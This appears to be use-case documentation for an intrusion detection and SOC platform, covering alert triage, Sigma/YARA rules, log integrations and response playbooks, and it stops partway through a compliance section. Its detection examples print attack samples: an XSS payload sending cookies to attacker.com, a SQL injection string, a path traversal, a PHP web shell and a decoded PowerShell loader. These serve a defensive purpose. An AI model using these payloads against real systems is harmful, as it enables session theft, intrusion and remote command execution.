# CYBER-SENTINEL-IDS: Detailed Use Cases & Examples

## Table of Contents
1. [Dashboard Monitoring](#1-dashboard-monitoring)
2. [Alert Management & Triage](#2-alert-management--triage)
3. [Detection Rules Management](#3-detection-rules-management)
4. [Log Source Integration](#4-log-source-integration)
5. [Response Playbooks & Automation](#5-response-playbooks--automation)
6. [Architecture & Third-Party Integration](#6-architecture--third-party-integration)
7. [Compliance & Audit Trail](#7-compliance--audit-trail)
8. [End-to-End Scenarios](#8-end-to-end-scenarios)

---

## 1. Dashboard Monitoring

### Use Case 1.1: Security Operations Center (SOC) Real-Time Monitoring

**Scenario**: Your SOC analyst starts their shift and needs a quick overview of the security posture.

**Example Workflow**:
```
1. Open Dashboard Tab (default view)
2. View Key Metrics:
   - Total Alerts: 47
   - Critical Alerts: 3 (requires immediate attention)
   - High Alerts: 12
   - Active Rules: 25 detection engines running
   - Log Sources: 8 active data feeds

3. Severity Distribution shows:
   - Critical: 3 (data exfiltration, brute force attacks)
   - High: 12 (web shells, privilege escalation)
   - Medium: 18 (suspicious processes)
   - Low: 10 (policy violations)
   - Info: 4 (baseline anomalies)
```

**Real-World Example**:
- **8:00 AM**: Dashboard shows 2 critical alerts
- **8:15 AM**: Critical count jumps to 5 → Indicates active incident
- **Action**: Click "Critical Alerts" card to filter and investigate

**Business Value**: 
- Reduces mean time to detect (MTTD) from hours to minutes
- Prioritizes analyst workload based on severity
- Provides executive visibility into security operations

---

## 2. Alert Management & Triage

### Use Case 2.1: Data Exfiltration Detection & Response

**Scenario**: Large volume of data transferred to external IP address detected.

**Alert Details**:
```json
{
  "severity": "critical",
  "title": "Potential Data Exfiltration Detected",
  "description": "Large volume of data transferred to external IP address",
  "source_ip": "192.168.1.50",
  "dest_ip": "45.33.22.11",
  "event_type": "data_exfiltration",
  "confidence": 0.92,
  "status": "new",
  "tags": ["data_loss", "suspicious_traffic"]
}
```

**Step-by-Step Response**:

1. **Initial Triage** (Status: New)
   - Review alert details
   - Check confidence score: 92% (high confidence)
   - Identify source: Internal workstation 192.168.1.50
   - Identify destination: Unknown external IP 45.33.22.11

2. **Investigation** (Click "Investigate" button)
   - Status changes to "investigating"
   - System logs action to audit trail
   - Analyst checks:
     * WHOIS lookup on 45.33.22.11
     * Historical traffic patterns from 192.168.1.50
     * User activity logs for that workstation
     * File access logs

3. **Containment** (Click "Contain" button)
   - Status changes to "contained"
   - Triggers containment playbook (requires approval):
     * Isolate workstation from network
     * Block destination IP at firewall
     * Preserve forensic evidence
     * Notify incident response team

4. **Resolution** (Click "Resolve" button)
   - Status changes to "resolved"
   - Post-incident actions:
     * Document findings
     * Update detection rules
     * Close incident ticket

**Real-World Timeline**:
```
09:23 AM - Alert generated (92% confidence)
09:25 AM - SOC analyst begins investigation
09:32 AM - External IP identified as known bad actor
09:35 AM - Containment initiated (workstation isolated)
09:45 AM - Forensics team takes memory dump
10:15 AM - Malware identified and removed
11:00 AM - Incident resolved, lessons learned documented
```

---

### Use Case 2.2: Brute Force Attack on SSH

**Scenario**: Multiple failed SSH login attempts from single source.

**Alert Details**:
```json
{
  "severity": "high",
  "title": "Brute Force Attack on SSH",
  "description": "Multiple failed SSH login attempts detected from single source",
  "source_ip": "203.0.113.45",
  "dest_ip": "192.168.1.10",
  "event_type": "brute_force",
  "confidence": 0.88,
  "tags": ["authentication", "ssh"]
}
```

**Investigation Process**:

1. **Pattern Analysis**:
   - 150 failed login attempts in 5 minutes
   - Target: Production web server (192.168.1.10)
   - Attack source: 203.0.113.45 (known VPN exit node)

2. **Evidence Collection**:
   - SSH auth logs showing failed attempts
   - Usernames attempted: root, admin, ubuntu, webmaster
   - No successful logins detected

3. **Automated Response** (Playbook Triggered):
   - Add source IP to blocklist
   - Implement rate limiting on SSH port
   - Enable 2FA requirement for SSH access
   - Alert security team via PagerDuty

4. **Outcome**:
   - Attack blocked within 2 minutes of detection
   - Zero successful unauthorized access
   - Firewall rule automatically updated

---

### Use Case 2.3: Web Shell Detection on Web Server

**Scenario**: Suspicious file upload and execution pattern detected.

**Alert Details**:
```json
{
  "severity": "high",
  "title": "Web Shell Detected",
  "description": "Suspicious file upload and execution pattern on web server",
  "source_ip": "198.51.100.23",
  "dest_ip": "192.168.1.100",
  "event_type": "web_attack",
  "confidence": 0.85,
  "tags": ["web_security", "malware"]
}
```

**Detection Logic**:
- File uploaded: `/var/www/uploads/image.php.jpg`
- File executed with system() function calls
- Outbound connections initiated from web server
- Pattern matches known web shell signatures

**Response Actions**:
1. Quarantine suspicious file
2. Disable web upload functionality
3. Scan all uploaded files for malware
4. Review web application firewall (WAF) logs
5. Patch vulnerable upload handler

**Business Impact**: Prevented backdoor access that could lead to:
- Complete server compromise
- Customer data breach
- Ransomware deployment
- Lateral movement to other systems

---

## 3. Detection Rules Management

### Use Case 3.1: Create Sigma Rule for PowerShell Attack Detection

**Scenario**: Security team wants to detect encoded PowerShell commands used by attackers.

**Rule Creation Steps**:

1. Click "Detection Rules" tab
2. Click "Create Rule" button
3. Fill in rule details:

```yaml
Name: Suspicious PowerShell Encoded Commands
Description: Detects encoded PowerShell commands that may indicate malicious activity
Rule Type: Sigma
Severity: Medium

Rule Content:
---
title: Encoded PowerShell Command Execution
id: ps-encoded-command-001
status: experimental
description: Detects execution of encoded PowerShell commands
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    CommandLine|contains:
      - '-enc'
      - '-EncodedCommand'
      - 'FromBase64String'
  condition: selection
falsepositives:
  - Legitimate administrative scripts
level: medium
tags:
  - attack.execution
  - attack.t1059.001

Tags: powershell, execution, defense_evasion
Enabled: Yes
```

**How It Works**:
1. System monitors Windows process creation logs
2. When PowerShell executes with `-enc` or `-EncodedCommand` parameter
3. Alert generated with context:
   - Process ID
   - Parent process
   - Encoded command string
   - User account
   - Hostname

**Real Detection Example**:
```
Command detected:
powershell.exe -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATw...

Decoded:
$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String("H4sI..."));
IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();

Analysis: Obfuscated malware loader attempting to download and execute payload
```

---

### Use Case 3.2: Create YARA Rule for Malware Detection

**Scenario**: Threat intelligence team receives indicators of compromise (IOCs) for new ransomware.

**Rule Creation**:

```yaml
Name: RansomX Variant Detection
Description: Detects RansomX ransomware based on file patterns and behavior
Rule Type: YARA
Severity: Critical

Rule Content:
rule RansomX_Ransomware {
    meta:
        description = "Detects RansomX ransomware variants"
        author = "SOC Team"
        date = "2025-01-15"
        threat_level = "critical"
    
    strings:
        $magic = { 4D 5A 90 00 03 }
        $ransom_note = "YOUR FILES HAVE BEEN ENCRYPTED" ascii wide
        $extension = ".ransomx" ascii
        $crypto_api1 = "CryptEncrypt" ascii
        $crypto_api2 = "CryptGenKey" ascii
        $mutex = "Global\\RansomXMutex" wide
    
    condition:
        $magic at 0 and 
        $ransom_note and 
        $extension and
        2 of ($crypto_api*) and
        $mutex
}

Tags: ransomware, malware, cryptography
Enabled: Yes
```

**Detection Trigger**:
- File scanned during upload to file server
- Matches YARA rule signature
- Alert generated with severity: Critical
- Automated response:
  1. Quarantine file immediately
  2. Isolate affected system
  3. Notify incident response team
  4. Initiate backup verification

---

### Use Case 3.3: Custom Anomaly Detection Rule

**Scenario**: Detect unusual network traffic patterns specific to your environment.

**Rule Creation**:

```yaml
Name: After-Hours Database Access Anomaly
Description: Detects database queries outside business hours from non-admin accounts
Rule Type: Custom
Severity: Medium

Rule Content:
{
  "trigger_conditions": [
    "event_type == 'database_query'",
    "time NOT BETWEEN '08:00' AND '18:00'",
    "user_role != 'admin'",
    "query_count > 100"
  ],
  "baseline": {
    "training_period": "30_days",
    "threshold_multiplier": 3.0
  },
  "actions": [
    "generate_alert",
    "collect_query_logs",
    "track_user_session"
  ]
}

Tags: database, anomaly, insider_threat
Enabled: Yes
```

**Example Detection**:
```
Trigger: Saturday 2:30 AM
User: jsmith@company.com (role: analyst)
Activity: 347 SELECT queries on customer_data table
Baseline: Normal activity for this user: 5-10 queries/day

Risk Score: 0.87 (High)
Possible Scenarios:
1. Data exfiltration attempt
2. Compromised credentials
3. Unauthorized report generation
```

---

## 4. Log Source Integration

### Use Case 4.1: Integrate AWS CloudTrail Logs

**Scenario**: Monitor AWS infrastructure for security events and compliance violations.

**Setup Steps**:

1. Click "Log Sources" tab
2. Click "Add Log Source"
3. Configure source:

```yaml
Name: AWS Production Environment
Source Type: Cloud Audit Logs (CloudTrail)

Configuration:
{
  "provider": "aws",
  "region": "us-east-1",
  "s3_bucket": "company-cloudtrail-logs",
  "access_method": "read-only-role",
  "iam_role_arn": "arn:aws:iam::123456789:role/SecurityMonitoringRole",
  "event_categories": [
    "Management",
    "Data",
    "Insight"
  ],
  "filter_patterns": [
    "ConsoleLogin",
    "AssumeRole",
    "PutBucketPolicy",
    "CreateAccessKey",
    "DeleteBucket"
  ]
}
```

**Events Detected**:

1. **Unauthorized Access Attempts**:
   ```json
   {
     "eventName": "ConsoleLogin",
     "eventTime": "2025-01-15T14:23:45Z",
     "sourceIPAddress": "185.220.101.45",
     "userIdentity": {
       "userName": "admin-user"
     },
     "errorCode": "Failed authentication",
     "userAgent": "Mozilla/5.0 (unknown)"
   }
   ```
   Alert: Multiple failed login attempts from Tor exit node

2. **Suspicious IAM Changes**:
   ```json
   {
     "eventName": "CreateAccessKey",
     "eventTime": "2025-01-15T03:15:22Z",
     "userIdentity": {
       "userName": "dev-account"
     },
     "requestParameters": {
       "userName": "admin-user"
     }
   }
   ```
   Alert: Non-admin user creating access keys for admin account (privilege escalation attempt)

3. **Data Exposure Risk**:
   ```json
   {
     "eventName": "PutBucketPolicy",
     "requestParameters": {
       "bucketName": "customer-data-prod",
       "bucketPolicy": {
         "Statement": [{
           "Effect": "Allow",
           "Principal": "*",
           "Action": "s3:GetObject"
         }]
       }
     }
   }
   ```
   Alert: S3 bucket with sensitive data made publicly accessible

**Integration Benefits**:
- Real-time monitoring of AWS API calls
- Compliance with SOC 2, PCI-DSS requirements
- Detect insider threats and compromised credentials
- Track configuration changes for audit purposes

---

### Use Case 4.2: Integrate Network Flow Data (NetFlow)

**Scenario**: Monitor network traffic patterns for anomalies and threats.

**Setup Configuration**:

```yaml
Name: Core Network Switches
Source Type: NetFlow/IPFIX

Configuration:
{
  "collector_ip": "10.0.1.100",
  "collector_port": 9995,
  "flow_version": "NetFlow v9",
  "export_devices": [
    "core-switch-01 (10.0.1.1)",
    "core-switch-02 (10.0.1.2)",
    "edge-router-01 (10.0.2.1)"
  ],
  "sampling_rate": "1:100",
  "aggregation_interval": "5 minutes"
}
```

**Detection Examples**:

1. **Command & Control (C2) Communication**:
   ```
   Pattern Detected:
   - Source: 192.168.5.142 (workstation)
   - Destination: 45.33.22.55:443 (known C2 server)
   - Protocol: HTTPS
   - Frequency: Beaconing every 60 seconds
   - Data volume: Small consistent packets (typical C2)
   
   Alert: Possible malware communication with C2 server
   Confidence: 0.89
   ```

2. **Port Scanning Activity**:
   ```
   Pattern Detected:
   - Source: 192.168.10.77
   - Destinations: 192.168.10.1-254
   - Ports: 22, 23, 3389, 445 (sequential)
   - Duration: 45 seconds
   - Success rate: 12% (active hosts)
   
   Alert: Internal port scanning - possible reconnaissance
   Confidence: 0.91
   ```

3. **DDoS Attack Detection**:
   ```
   Pattern Detected:
   - Target: 203.0.113.100 (web server)
   - Sources: 1,247 unique IPs
   - Protocol: TCP SYN flood
   - Rate: 45,000 packets/second
   - Legitimate traffic: <5%
   
   Alert: DDoS attack in progress
   Automated Response: Enable rate limiting, activate DDoS mitigation
   ```

---

### Use Case 4.3: Integrate Web Application Firewall (WAF) Logs

**Scenario**: Monitor web application attacks and SQL injection attempts.

**Setup Configuration**:

```yaml
Name: Production Web Application
Source Type: WAF Logs

Configuration:
{
  "waf_provider": "AWS WAF / CloudFront",
  "log_destination": "CloudWatch Logs",
  "log_stream": "/aws/waf/production",
  "rule_groups": [
    "OWASP Top 10",
    "SQL Injection",
    "XSS Protection",
    "Rate Limiting"
  ],
  "alert_threshold": "block"
}
```

**Attack Detection Examples**:

1. **SQL Injection Attempt**:
   ```
   Request:
   GET /api/users?id=1' OR '1'='1 HTTP/1.1
   Host: api.company.com
   User-Agent: sqlmap/1.6
   
   WAF Action: BLOCKED
   Rule Matched: SQL_INJECTION_RULE_001
   Threat Score: 95/100
   
   Alert Generated:
   - Attack Type: SQL Injection
   - Severity: High
   - Source IP: 185.220.101.23
   - Target: /api/users endpoint
   ```

2. **Cross-Site Scripting (XSS)**:
   ```
   Request:
   POST /comment HTTP/1.1
   Content: <script>document.location='http://attacker.com/?c='+document.cookie</script>
   
   WAF Action: BLOCKED
   Rule Matched: XSS_PROTECTION_RULE_003
   
   Alert: XSS attempt blocked - cookie theft attempt
   ```

3. **Directory Traversal**:
   ```
   Request:
   GET /download?file=../../../../etc/passwd HTTP/1.1
   
   WAF Action: BLOCKED
   Rule Matched: PATH_TRAVERSAL_RULE_002
   
   Alert: Directory traversal attempt - attempting to access system files
   ```

---

## 5. Response Playbooks & Automation

### Use Case 5.1: Credential Compromise Response Playbook

**Scenario**: System detects compromised credentials being used from unusual location.

**Playbook Configuration**:

```yaml
Name: Credential Compromise Response
Description: Automated response for detected credential theft or abuse

Trigger Conditions:
- event_type == "suspicious_login"
- geolocation_anomaly == true
- confidence_score >= 0.80
- failed_mfa_attempts > 3

Actions (Requires Human Approval):

1. Immediate Actions (Auto-Execute if confidence > 0.90):
   - Revoke active session tokens
   - Force logout from all devices
   - Disable account temporarily (1 hour)

2. Investigation Actions:
   - Collect authentication logs (last 7 days)
   - Retrieve IP geolocation data
   - Check for concurrent sessions
   - Review recent API key usage

3. Notification Actions:
   - Send alert to user via email/SMS
   - Notify security team via PagerDuty
   - Create incident ticket in ServiceNow
   - Post to Slack #security-incidents channel

4. Remediation Actions (After Approval):
   - Force password reset
   - Revoke all API keys
   - Regenerate OAuth tokens
   - Enable mandatory 2FA
   - Add source IP to watchlist

5. Evidence Collection:
   - Export authentication logs
   - Capture user activity timeline
   - Document accessed resources
   - Record all automated actions taken
```

**Real-World Example**:

```
Timeline:

14:23 UTC - Alert Triggered
- User: sarah.johnson@company.com
- Login from: Lagos, Nigeria (185.220.101.45)
- User's typical location: San Francisco, USA
- Device: Unknown (Windows 10, Chrome)
- MFA: 4 failed attempts, then successful

14:24 UTC - Automated Actions Initiated
- Session tokens revoked
- Account temporarily disabled
- User notified via SMS: "Unusual login detected. Account locked for security."

14:25 UTC - SOC Analyst Review
- Reviews login timeline
- Checks if user is traveling (calendar integration)
- Confirms: User not traveling, credential compromise likely

14:27 UTC - Approval Granted for Full Response
- Password reset link sent to verified email
- All API keys revoked
- OAuth tokens regenerated
- 2FA enforced on account

14:45 UTC - User Response
- User confirms: "I did not log in from Nigeria"
- Resets password
- Reviews account activity
- No unauthorized access to sensitive data

15:00 UTC - Incident Resolved
- New credentials verified
- Account restored with enhanced security
- Post-incident report generated
```

**Business Impact**:
- Detected and contained breach in 2 minutes
- Zero data exfiltration
- Prevented lateral movement
- User restored with minimal disruption (22 minutes)

---

### Use Case 5.2: Container Isolation Playbook

**Scenario**: Malware detected in Kubernetes pod, requires immediate isolation.

**Playbook Configuration**:

```yaml
Name: Container Isolation and Forensics
Description: Isolate compromised containers from the network

Trigger Conditions:
- source_type == "kubernetes"
- event_type IN ["malware_detected", "suspicious_process", "crypto_miner"]
- confidence_score >= 0.85

Pre-Flight Checks:
- Verify pod is not critical infrastructure (DB, auth service)
- Check if pod is part of auto-scaling group
- Confirm backup pods available

Actions (Requires Approval for Production):

1. Immediate Isolation:
   - Remove all NetworkPolicy egress rules
   - Block pod-to-pod communication
   - Preserve pod state (do not terminate)
   - Label pod: compromised=true, isolated=true

2. Forensic Evidence Collection:
   - Capture memory dump using kubectl debug
   - Export container logs (stdout/stderr)
   - Copy /var/log/* to evidence storage
   - Snapshot filesystem using tar
   - Extract running processes (ps aux)
   - Capture network connections (netstat)

3. Analysis Preparation:
   - Push evidence to S3 forensics bucket
   - Create isolated analysis environment
   - Tag evidence with incident ID
   - Preserve chain of custody metadata

4. Incident Ticket Creation:
   - ServiceNow: High Priority Incident
   - Assign to: Security Incident Response Team
   - Attach: Evidence manifest, initial analysis
   - SLA: 2 hour response time

5. Team Notifications:
   - PagerDuty: Incident created
   - Slack: #security-alerts channel
   - Email: security-team@company.com
   - Dashboard: Update compromised asset count

6. Remediation Options (Human Decision):
   - Option A: Terminate pod, rebuild from clean image
   - Option B: Restore from last known good snapshot
   - Option C: Keep isolated for extended forensics
```

**Kubernetes Implementation**:

```yaml
# Original NetworkPolicy (allows egress)
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: web-app-policy
spec:
  podSelector:
    matchLabels:
      app: web-app
  egress:
    - to:
      - podSelector:
          matchLabels:
            app: database

# After Isolation (blocks all egress)
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: web-app-isolation
spec:
  podSelector:
    matchLabels:
      app: web-app
      compromised: "true"
  policyTypes:
    - Egress
  egress: []  # Empty = block all
```

**Real-World Example**:

```
Incident: Crypto-mining malware in web application pod

16:45 - Detection
- CPU usage spike: 95% (normal: 15-20%)
- Outbound connection to known mining pool: xmr-pool.darknet.org
- Process: /tmp/.hidden/xmrig (cryptocurrency miner)

16:46 - Automated Response Initiated
- Pod labeled: compromised=true
- NetworkPolicy updated: All egress blocked
- Pod remains running (for forensics)

16:47 - Forensic Collection
- Memory dump: 2.4 GB captured
- Logs extracted: 450 MB
- Filesystem snapshot: 1.8 GB
- Evidence uploaded to S3: s3://forensics/incident-2025-01-15-001/

16:50 - Human Analyst Review
- Confirms: Malware introduced via vulnerable dependency
- Root cause: Outdated npm package with known vulnerability
- Decision: Terminate pod, rebuild with patched dependencies

17:15 - Remediation Complete
- Pod terminated
- New pod deployed with patched image
- Vulnerability scanner added to CI/CD pipeline
- Incident documented in knowledge base

Impact:
- Malware isolated: 1 minute
- Evidence preserved: Complete
- Service downtime: 30 minutes (pod rebuild)
- Data breach: None
- Cost savings: ~$5,000 (prevented crypto-mining on infrastructure)
```

---

### Use Case 5.3: Web Shell Removal Playbook

**Scenario**: Web shell detected on production web server.

**Playbook Configuration**:

```yaml
Name: Web Shell Detection and Removal
Description: Quarantine malicious files and block attacker

Trigger Conditions:
- file_upload_detected == true
- file_execution_pattern == "webshell_signature"
- outbound_connections_from_webserver == true
- confidence_score >= 0.80

Actions (Multi-Signal Confirmation Required):

1. File Analysis:
   - Calculate file hash (SHA-256)
   - Check against known malware database
   - Perform static code analysis
   - Identify embedded functions: system(), exec(), eval()

2. Immediate Quarantine:
   - Move file to /quarantine directory
   - Set permissions: 000 (no read/write/execute)
   - Create backup for forensics
   - Update file integrity monitoring whitelist

3. Attacker IP Blocking:
   - Extract source IP from WAF logs
   - Add to firewall blocklist (iptables/AWS Security Group)
   - Update CloudFlare WAF rules
   - Add to threat intelligence feed

4. Evidence Collection:
   - Web server access logs (last 24 hours)
   - Application logs showing file upload
   - Network traffic logs (source IP activity)
   - File modification timeline

5. Vulnerability Assessment:
   - Identify upload handler vulnerability
   - Check for other uploaded files
   - Scan entire web directory for malware
   - Review upload validation code

6. Remediation:
   - Patch vulnerable upload handler
   - Implement file type validation
   - Add virus scanning on upload
   - Enable Content Security Policy headers
```

**Real-World Example**:

```
Incident: PHP web shell uploaded via contact form

Timeline:

11:23 - Attacker Reconnaissance
- User-Agent: Mozilla/5.0 (Pentesting Framework)
- Path traversal attempts: /admin, /upload, /files
- Vulnerability found: Unrestricted file upload in /contact-form

11:45 - Web Shell Upload
- File: "profile-image.php.jpg" (double extension)
- Size: 4.2 KB
- Content: <?php system($_GET['cmd']); ?>
- Upload successful (validation bypassed)

11:47 - Initial Execution
- Request: GET /uploads/profile-image.php.jpg?cmd=whoami
- Response: www-data (web server user)
- Alert: Suspicious file execution detected

11:48 - Automated Detection
- Signature match: Generic PHP web shell
- Confidence: 0.92
- Evidence: 
  * File contains system() function
  * Accepts $_GET parameters
  * Initiated network connection

11:49 - Automated Response (Approved)
- File quarantined: /quarantine/profile-image.php.jpg
- Attacker IP blocked: 198.51.100.45
- File upload disabled temporarily

11:52 - Human Analysis
- Reviews attacker activity:
  * Command executed: whoami, id, ls -la
  * Attempted: cat /etc/passwd (blocked by permissions)
  * No lateral movement detected
  * No data exfiltration confirmed

12:05 - Remediation Applied
- Upload handler patched:
  * File type validation: Check MIME type AND extension
  * File content scanning: ClamAV integration
  * Filename sanitization: Strip special characters
  * Upload directory: Set noexec permission

12:30 - Verification
- Penetration test performed
- Upload vulnerability: Fixed
- Web shell: Permanently removed
- Incident: Closed

Impact:
- Detection to containment: 2 minutes
- Attacker access: Limited to www-data user
- Data accessed: None
- Systems compromised: 1 web server
- Recovery time: 45 minutes
```

---

## 6. Architecture & Third-Party Integration

### Use Case 6.1: Elasticsearch Integration for Log Storage

**Scenario**: Store and search millions of security events with sub-second query performance.

**Configuration**:

```yaml
Connector Name: Production Elasticsearch Cluster
Connector Type: ElasticSearch

Configuration:
{
  "cluster_url": "https://elasticsearch.company.com:9200",
  "authentication": "api_key",
  "api_key": "[REDACTED]",
  "index_pattern": "security-events-{yyyy.MM.dd}",
  "index_lifecycle": {
    "hot_phase": "7 days",
    "warm_phase": "30 days",
    "cold_phase": "90 days",
    "delete_after": "365 days"
  },
  "shards": 3,
  "replicas": 1,
  "refresh_interval": "5s"
}
```

**Index Mapping**:

```json
{
  "mappings": {
    "properties": {
      "timestamp": { "type": "date" },
      "severity": { "type": "keyword" },
      "source_ip": { "type": "ip" },
      "dest_ip": { "type": "ip" },
      "event_type": { "type": "keyword" },
      "description": { "type": "text" },
      "raw_payload": { "type": "text" },
      "confidence": { "type": "float" },
      "tags": { "type": "keyword" },
      "user": { "type": "keyword" },
      "hostname": { "type": "keyword" }
    }
  }
}
```

**Query Examples**:

1. **Find all critical alerts in last 24 hours**:
   ```json
   GET security-events-*/_search
   {
     "query": {
       "bool": {
         "must": [
           { "term": { "severity": "critical" } },
           { "range": { "timestamp": { "gte": "now-24h" } } }
         ]
       }
     },
     "sort": [{ "timestamp": "desc" }]
   }
   ```

2. **Identify all activity from suspicious IP**:
   ```json
   GET security-events-*/_search
   {
     "query": {
       "term": { "source_ip": "185.220.101.45" }
     },
     "aggs": {
       "event_types": {
         "terms": { "field": "event_type" }
       }
     }
   }
   ```

3. **Detect lateral movement patterns**:
   ```json
   GET security-events-*/_search
   {
     "query": {
       "bool": {
         "must": [
           { "terms": { "event_type": ["ssh_login", "smb_connection", "rdp_session"] } },
           { "range": { "timestamp": { "gte": "now-1h" } } }
         ]
       }
     },
     "aggs": {
       "by_source": {
         "terms": { "field": "source_ip" },
         "aggs": {
           "unique_destinations": {
             "cardinality": { "field": "dest_ip" }
           }
         }
       }
     }
   }
   ```

**Benefits**:
- Query 1 billion+ events in <1 second
- Full-text search across all event fields
- Time-series analysis and aggregations
- Horizontal scaling to petabyte scale
- Integration with Kibana for dashboards

---

### Use Case 6.2: Splunk SIEM Integration

**Scenario**: Forward alerts to existing Splunk deployment for correlation with other security tools.

**Configuration**:

```yaml
Connector Name: Splunk Enterprise SIEM
Connector Type: Splunk

Configuration:
{
  "splunk_hec_url": "https://splunk.company.com:8088/services/collector",
  "authentication": "hec_token",
  "hec_token": "[REDACTED]",
  "source": "cyber_sentinel_ids",
  "sourcetype": "_json",
  "index": "security",
  "ssl_verify": true
}
```

**Event Forwarding**:

```json
POST https://splunk.company.com:8088/services/collector
Authorization: Splunk [HEC_TOKEN]

{
  "time": 1705334567,
  "host": "ids-sensor-01",
  "source": "cyber_sentinel_ids",
  "sourcetype": "_json",
  "index": "security",
  "event": {
    "alert_id": "a7f3d8c2-1234-5678-9abc-def012345678",
    "severity": "critical",
    "title": "Potential Data Exfiltration Detected",
    "source_ip": "192.168.1.50",
    "dest_ip": "45.33.22.11",
    "confidence": 0.92,
    "timestamp": "2025-01-15T14:23:45Z"
  }
}
```

**Splunk Correlation Rules**:

```spl
# Detect multi-stage attack pattern
index=security sourcetype="_json"
| stats count by source_ip, event_type
| where count > 5
| join source_ip [
    search index=firewall action=blocked
  ]
| where event_type="reconnaissance" OR event_type="exploitation"
| eval risk_score=count*severity_weight
| where risk_score > 50
| alert
```

**Use Cases**:
- Correlate IDS alerts with firewall logs
- Enrich alerts with threat intelligence
- Create executive dashboards
- Generate compliance reports (SOC 2, PCI-DSS)

---

### Use Case 6.3: AWS S3 Integration for Evidence Storage

**Scenario**: Store forensic evidence (pcaps, logs, memory dumps) in immutable S3 storage.

**Configuration**:

```yaml
Connector Name: Forensics Evidence Bucket
Connector Type: AWS S3

Configuration:
{
  "region": "us-east-1",
  "bucket_name": "company-security-forensics",
  "access_method": "iam_role",
  "iam_role_arn": "arn:aws:iam::123456789:role/ForensicsStorageRole",
  "encryption": "AES-256",
  "versioning": "enabled",
  "object_lock": {
    "enabled": true,
    "mode": "compliance",
    "retention_days": 2555  # 7 years for compliance
  },
  "lifecycle_policy": {
    "transition_to_glacier": 90,  # Archive after 90 days
    "transition_to_deep_archive": 365  # Deep archive after 1 year
  }
}
```

**Evidence Storage Structure**:

```
s3://company-security-forensics/
├── incidents/
│   ├── 2025-01-15-001-data-exfiltration/
│   │   ├── metadata.json
│   │   ├── alert.json
│   │   ├── network_capture.pcap
│   │   ├── system_logs.tar.gz
│   │   ├── memory_dump.dmp
│   │   ├── timeline.json
│   │   └── chain_of_custody.pdf
│   ├── 2025-01-15-002-brute-force/
│   │   └── ...
├── pcap_archives/
│   ├── 2025/01/15/
│   │   ├── core-switch-01_20250115_000000.pcap
│   │   ├── core-switch-01_20250115_010000.pcap
│   │   └── ...
└── audit_logs/
    └── 2025/01/
        ├── audit_2025-01-15.ndjson
        └── ...
```

**Chain of Custody Metadata**:

```json
{
  "incident_id": "2025-01-15-001",
  "evidence_id": "EVD-20250115-001",
  "collected_by": "ids-sensor-01",
  "collection_timestamp": "2025-01-15T14:48:23Z",
  "evidence_type": "network_capture",
  "file_hash": {
    "sha256": "a7f3d8c21234567890abcdef0123456789abcdef0123456789abcdef01234567",
    "md5": "d41d8cd98f00b204e9800998ecf8427e"
  },
  "chain_of_custody": [
    {
      "actor": "system",
      "action": "collected",
      "timestamp": "2025-01-15T14:48:23Z"
    },
    {
      "actor": "analyst-jsmith",
      "action": "reviewed",
      "timestamp": "2025-01-15T15:12:45Z"
    },
    {
      "actor": "legal-team",
      "action": "requested",
      "timestamp": "2025-01-16T09:30:00Z"
    }
  ],
  "retention_policy": "7_years_compliance",
  "classification": "confidential"
}
```

**Benefits**:
- Immutable storage (compliance requirement)
- Cost-effective long-term retention
- Automatic lifecycle management
- Versioning for audit trail
- 99.999999999% durability

---

### Use Case 6.4: PagerDuty Integration for Incident Response

**Scenario**: Automatically create incidents and alert on-call engineers for critical threats.

**Configuration**:

```yaml
Connector Name: PagerDuty Incident Response
Connector Type: SOAR

Configuration:
{
  "integration_type": "pagerduty",
  "api_key": "[REDACTED]",
  "routing_key": "[REDACTED]",
  "escalation_policy_id": "P123ABC",
  "service_id": "PSERVICE123",
  "incident_priority": {
    "critical": "P1",
    "high": "P2",
    "medium": "P3",
    "low": "P4"
  },
  "auto_create": {
    "critical": true,
    "high": true,
    "medium": false,
    "low": false
  }
}
```

**Incident Creation**:

```json
POST https://api.pagerduty.com/incidents
Authorization: Token token=[API_KEY]

{
  "incident": {
    "type": "incident",
    "title": "CRITICAL: Data Exfiltration Detected - 192.168.1.50",
    "service": {
      "id": "PSERVICE123",
      "type": "service_reference"
    },
    "urgency": "high",
    "priority": {
      "id": "P1",
      "type": "priority_reference"
    },
    "body": {
      "type": "incident_body",
      "details": "Large volume of data transferred to external IP 45.33.22.11. Confidence: 92%. Immediate investigation required."
    },
    "escalation_policy": {
      "id": "P123ABC",
      "type": "escalation_policy_reference"
    },
    "custom_fields": {
      "alert_id": "a7f3d8c2-1234-5678-9abc-def012345678",
      "source_ip": "192.168.1.50",
      "dest_ip": "45.33.22.11",
      "confidence": "0.92"
    }
  }
}
```

**Escalation Flow**:

```
1. Critical Alert Generated (14:23)
   ↓
2. PagerDuty Incident Created (14:23)
   ↓
3. On-Call Engineer Notified (14:23)
   - Push notification
   - SMS
   - Phone call
   ↓
4. If No Acknowledgment (5 minutes)
   ↓
5. Escalate to Security Lead (14:28)
   ↓
6. If No Acknowledgment (5 minutes)
   ↓
7. Escalate to Security Director (14:33)
   ↓
8. Parallel Notification to Security Team Slack Channel
```

**Benefits**:
- Guaranteed notification delivery
- 24/7 incident response coverage
- Escalation to ensure accountability
- Integration with on-call schedules
- Incident metrics and SLA tracking

---

## 7. Compliance & Audit Trail

### Use Case 7.1: SOC 2 Compliance Monitoring

**Scenario**: Demonstrate continuous monitoring and incident response for SOC 2 audit.

**Required Evidence**:

1. **Detection Capabilities**:
   ```
   - 25 active detection rules covering:
     * Unauthorized access attempts
     * Data exfiltration
     * Malware execution
     * Configuration changes
     * Privilege escalation
   
   - Detection rule coverage map:
     * CIS Critical Security Controls: 18/20 implemented
     * MITRE ATT&CK Framework: 47 tactics/techniques covered
   ```

2. **Incident Response Documentation**:
   ```
   - Mean Time to Detect (MTTD): 2.3 minutes
   - Mean Time to Respond (MTTR): 18.7 minutes
   - Incident response playbooks: 12 documented
   - Human approval required for: All blocking actions
   ```

3. **Audit Trail Evidence**:
   ```sql
   SELECT 
     action,
     user,
     resource_type,
     timestamp,
     details
   FROM audit_logs
   WHERE timestamp >= '2025-01-01'
   ORDER BY timestamp DESC
   
   Results:
   - Total audit entries: 147,293
   - User actions logged: 100%
   - System actions logged: 100%
